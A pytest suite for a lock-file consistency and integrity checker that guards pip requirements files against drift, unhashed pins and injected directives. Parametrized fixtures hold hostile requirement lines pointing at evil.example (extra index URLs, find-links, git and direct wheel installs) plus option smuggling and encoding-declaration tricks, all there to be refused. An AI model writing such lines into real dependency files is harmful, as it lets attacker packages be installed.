# SPDX-FileCopyrightText: 2026 Ivan Rozenblad
# SPDX-License-Identifier: Apache-2.0

"""Unit tests for scripts/check_locks.py (uv.lock <-> pip-lock consistency gate)."""

from pathlib import Path

import pytest

from scripts.check_locks import decoded, drift, integrity, main, uv_lock_hashes, uv_lock_versions

_UV_LOCK = """
version = 1

[[package]]
name = "numpy"
version = "2.5.0"

[[package]]
name = "Ruff"
version = "0.15.18"
"""


def _write(dirpath: Path, name: str, body: str) -> Path:
    path = dirpath / name
    path.write_text(body, encoding="utf-8")
    return path


@pytest.mark.unit
def test_parses_and_normalises_names(tmp_path: Path) -> None:
    versions = uv_lock_versions(_write(tmp_path, "uv.lock", _UV_LOCK))
    # PEP 503: "Ruff" is normalised to "ruff".
    assert versions == {"numpy": {"2.5.0": ()}, "ruff": {"0.15.18": ()}}


@pytest.mark.unit
def test_consistent_lock_has_no_drift(tmp_path: Path) -> None:
    versions = uv_lock_versions(_write(tmp_path, "uv.lock", _UV_LOCK))
    lock = _write(
        tmp_path,
        "requirements.lock",
        "# header\nnumpy==2.5.0 \\\n    --hash=sha256:abc\nruff==0.15.18 ; sys_platform == 'linux'\n",
    )
    assert drift(lock, versions) == []


@pytest.mark.unit
def test_version_mismatch_and_missing_are_reported(tmp_path: Path) -> None:
    versions = uv_lock_versions(_write(tmp_path, "uv.lock", _UV_LOCK))
    lock = _write(tmp_path, "requirements.lock", "numpy==2.4.6\nmem0ai==0.1.27\n")
    problems = drift(lock, versions)
    assert any("numpy==2.4.6" in p and "2.5.0" in p for p in problems)
    assert any("mem0ai" in p and "MISSING" in p for p in problems)


@pytest.mark.unit
def test_main_exit_codes(tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    uv = _write(tmp_path, "uv.lock", _UV_LOCK_HASHED)
    good = _write(tmp_path, "good.lock", f"numpy==2.5.0 \\\n    --hash=sha256:{_WHEEL}\n")
    bad = _write(tmp_path, "bad.lock", f"numpy==9.9.9 \\\n    --hash=sha256:{_WHEEL}\n")
    unhashed = _write(tmp_path, "unhashed.lock", "numpy==2.5.0\n")
    assert main(["--uv-lock", str(uv), "--lock", str(good)]) == 0
    assert main(["--uv-lock", str(uv), "--lock", str(bad)]) == 1
    # Versions agree, but a pin with no hash is refused: pip would fetch by name.
    assert main(["--uv-lock", str(uv), "--lock", str(unhashed)]) == 1
    assert main(["--uv-lock", str(uv), "--lock", str(tmp_path / "nope.lock")]) == 2


# --- integrity: an allow-list of line shapes, every pin hashed, hashes ⊆ uv.lock ---

_WHEEL = "a" * 64
_SDIST = "b" * 64
_FOREIGN = "c" * 64

_UV_LOCK_HASHED = f"""
version = 1

[[package]]
name = "numpy"
version = "2.5.0"
sdist = {{ url = "https://files.pythonhosted.org/numpy-2.5.0.tar.gz", hash = "sha256:{_SDIST}" }}
wheels = [
    {{ url = "https://files.pythonhosted.org/numpy-2.5.0-cp312.whl", hash = "sha256:{_WHEEL}" }},
]

[[package]]
name = "Ruff"
version = "0.15.18"
wheels = [
    {{ url = "https://files.pythonhosted.org/ruff.whl", hash = "sha256:{_WHEEL}" }},
]
"""

_GOOD_BODY = (
    "# header comment\n"
    "\n"
    f"numpy==2.5.0 \\\n    --hash=sha256:{_SDIST} \\\n    --hash=sha256:{_WHEEL}\n"
    f"ruff==0.15.18 ; platform_python_implementation != 'PyPy' \\\n    --hash=sha256:{_WHEEL}\n"
)


def _integrity(tmp_path: Path, body: str) -> list[str]:
    hashes = uv_lock_hashes(_write(tmp_path, "uv.lock", _UV_LOCK_HASHED))
    return integrity(_write(tmp_path, "requirements.lock", body), hashes)


@pytest.mark.unit
def test_uv_lock_hashes_collects_sdist_and_wheels(tmp_path: Path) -> None:
    hashes = uv_lock_hashes(_write(tmp_path, "uv.lock", _UV_LOCK_HASHED))
    assert hashes[("numpy", "2.5.0")] == {_SDIST, _WHEEL}
    assert hashes[("ruff", "0.15.18")] == {_WHEEL}


@pytest.mark.unit
def test_a_well_formed_fully_hashed_lock_passes(tmp_path: Path) -> None:
    assert _integrity(tmp_path, _GOOD_BODY) == []


@pytest.mark.unit
@pytest.mark.parametrize(
    "injected",
    [
        "--extra-index-url https://evil.example/simple",
        "--index-url https://evil.example/simple",
        "--find-links https://evil.example/wheels",
        "-i https://evil.example/simple",
        "-r other-requirements.txt",
        "-c constraints.txt",
        "-e git+https://evil.example/repo.git#egg=pkg",
        "--trusted-host evil.example",
        "evil @ https://evil.example/evil-1.0-py3-none-any.whl",
        "https://evil.example/evil-1.0-py3-none-any.whl",
        "evil>=1.0",
    ],
)
def test_option_url_and_unpinned_lines_are_refused(tmp_path: Path, injected: str) -> None:
    # Each passed the version-only check: none is a name==version that disagrees.
    body = _GOOD_BODY + injected + "\n"
    problems = _integrity(tmp_path, body)
    assert any("not a pin, hash or comment line" in p for p in problems), problems


@pytest.mark.unit
def test_an_option_riding_on_a_pin_line_is_refused(tmp_path: Path) -> None:
    body = _GOOD_BODY.replace(
        "numpy==2.5.0 \\", "numpy==2.5.0 --config-settings=--build-option=--evil \\"
    )
    assert _integrity(tmp_path, body)


@pytest.mark.unit
def test_an_option_smuggled_in_a_marker_is_refused(tmp_path: Path) -> None:
    body = _GOOD_BODY.replace("!= 'PyPy'", "!= 'PyPy' --global-option=--evil")
    assert any("marker outside the allowed grammar" in p for p in _integrity(tmp_path, body))


@pytest.mark.unit
def test_a_pin_without_a_hash_is_refused(tmp_path: Path) -> None:
    body = _GOOD_BODY + "numpy==2.5.0\n"
    assert any("carries no --hash" in p for p in _integrity(tmp_path, body))


@pytest.mark.unit
def test_a_hash_uv_lock_does_not_record_is_refused(tmp_path: Path) -> None:
    body = _GOOD_BODY.replace(f"--hash=sha256:{_SDIST}", f"--hash=sha256:{_FOREIGN}")
    assert any("is not recorded in uv.lock" in p for p in _integrity(tmp_path, body))


@pytest.mark.unit
def test_a_hash_of_another_version_is_refused(tmp_path: Path) -> None:
    # ruff's wheel hash is right for 0.15.18 only; on a different version it is foreign.
    body = _GOOD_BODY.replace("ruff==0.15.18", "ruff==0.15.17")
    assert any("is not recorded in uv.lock" in p for p in _integrity(tmp_path, body))


@pytest.mark.unit
@pytest.mark.parametrize(
    "hash_line",
    [
        f"    --hash=sha512:{'a' * 128}",
        f"    --hash=md5:{'a' * 32}",
        f"    --hash=sha256:{'A' * 64}",
        f"    --hash=sha256:{'a' * 63}",
    ],
)
def test_a_hash_outside_lowercase_sha256_is_refused(tmp_path: Path, hash_line: str) -> None:
    body = _GOOD_BODY.replace(f"    --hash=sha256:{_WHEEL}\nruff", f"{hash_line}\nruff")
    assert _integrity(tmp_path, body)


@pytest.mark.unit
def test_a_dangling_continuation_and_an_orphan_hash_are_refused(tmp_path: Path) -> None:
    dangling = _GOOD_BODY.rstrip("\n") + " \\\n"
    assert any("ends inside a line continuation" in p for p in _integrity(tmp_path, dangling))
    orphan = f"    --hash=sha256:{_WHEEL}\n" + _GOOD_BODY
    assert any("continues no pin" in p for p in _integrity(tmp_path, orphan))


@pytest.mark.unit
def test_syntax_only_skips_the_uv_lock_comparison(tmp_path: Path) -> None:
    # A stale lock on an unrepaired dependency PR: the superseded version's hash
    # is absent from uv.lock by definition, yet the file is safe to install from.
    stale = _GOOD_BODY.replace("ruff==0.15.18", "ruff==0.15.17")
    lock = _write(tmp_path, "stale.lock", stale)
    assert integrity(lock, None) == []
    uv = _write(tmp_path, "uv.lock", _UV_LOCK_HASHED)
    assert main(["--syntax-only", "--uv-lock", str(uv), "--lock", str(lock)]) == 0
    assert main(["--uv-lock", str(uv), "--lock", str(lock)]) == 1
    hostile = _write(tmp_path, "hostile.lock", _GOOD_BODY + "--extra-index-url https://x\n")
    assert main(["--syntax-only", "--uv-lock", str(uv), "--lock", str(hostile)]) == 1


@pytest.mark.unit
def test_the_shipped_locks_pass_the_full_check() -> None:
    # The committed artifacts themselves, not a fixture: a regeneration that
    # reintroduced a foreign hash or an option line turns this red locally.
    assert main([]) == 0


# --- the bytes pip decodes, not the text Python happens to read ------------
# Found by review on #347: pip honours a BOM and a PEP 263 declaration, so a
# comment can decode into a directive the grammar above never saw.

_UNICODE_ESCAPE = (
    "# coding: unicode_escape\n# harmless \\n--extra-index-url https://example.invalid/simple\n"
)


def _bytes_lock(tmp_path: Path, data: bytes) -> list[str]:
    hashes = uv_lock_hashes(_write(tmp_path, "uv.lock", _UV_LOCK_HASHED))
    lock = tmp_path / "requirements.lock"
    lock.write_bytes(data)
    return integrity(lock, hashes)


@pytest.mark.unit
@pytest.mark.parametrize(
    "header",
    [
        _UNICODE_ESCAPE,
        "# -*- coding: latin-1 -*-\n",
        "# vim: set fileencoding=utf-16 :\n",
        "#coding=utf-7\n",
    ],
)
def test_an_encoding_declaration_is_refused(tmp_path: Path, header: str) -> None:
    problems = _bytes_lock(tmp_path, (header + _GOOD_BODY).encode())
    assert any("encoding declaration" in p for p in problems), problems


@pytest.mark.unit
def test_an_encoding_declaration_is_refused_past_pips_two_lines(tmp_path: Path) -> None:
    # pip reads only the first two lines for it; refusing everywhere costs nothing.
    body = _GOOD_BODY + "# coding: latin-1\n"
    assert any("encoding declaration" in p for p in _bytes_lock(tmp_path, body.encode()))


@pytest.mark.unit
@pytest.mark.parametrize(
    "data",
    [
        b"\xef\xbb\xbf" + _GOOD_BODY.encode(),
        _GOOD_BODY.encode("utf-16"),
        _GOOD_BODY.encode("utf-32"),
    ],
    ids=["utf-8-bom", "utf-16", "utf-32"],
)
def test_a_byte_order_mark_is_refused_without_crashing(tmp_path: Path, data: bytes) -> None:
    problems = _bytes_lock(tmp_path, data)
    assert any("byte-order mark" in p for p in problems), problems
    uv = _write(tmp_path, "uv.lock", _UV_LOCK_HASHED)
    assert main(["--uv-lock", str(uv), "--lock", str(tmp_path / "requirements.lock")]) == 1


@pytest.mark.unit
def test_invalid_utf8_is_refused(tmp_path: Path) -> None:
    # pip would fall back to the locale encoding and see different text.
    problems = _bytes_lock(tmp_path, b"# caf\xe9\n" + _GOOD_BODY.encode())
    assert any("not valid UTF-8" in p for p in problems), problems


@pytest.mark.unit
@pytest.mark.parametrize("char", ["\r", "\x0c", "\x00", "\x1b", "\x85", "\t"])
def test_a_control_character_is_refused(tmp_path: Path, char: str) -> None:
    body = _GOOD_BODY.replace("# header comment", f"# header{char}comment")
    assert any("control character" in p for p in _bytes_lock(tmp_path, body.encode()))


@pytest.mark.unit
def test_non_ascii_text_in_a_comment_is_allowed(tmp_path: Path) -> None:
    # The shipped headers carry an em dash; UTF-8 decodes it the same way pip does.
    body = _GOOD_BODY.replace("# header comment", "# header \u2014 comment")
    assert _bytes_lock(tmp_path, body.encode()) == []
    text, problems = decoded(tmp_path / "requirements.lock")
    assert problems == [] and text is not None and "\u2014" in text
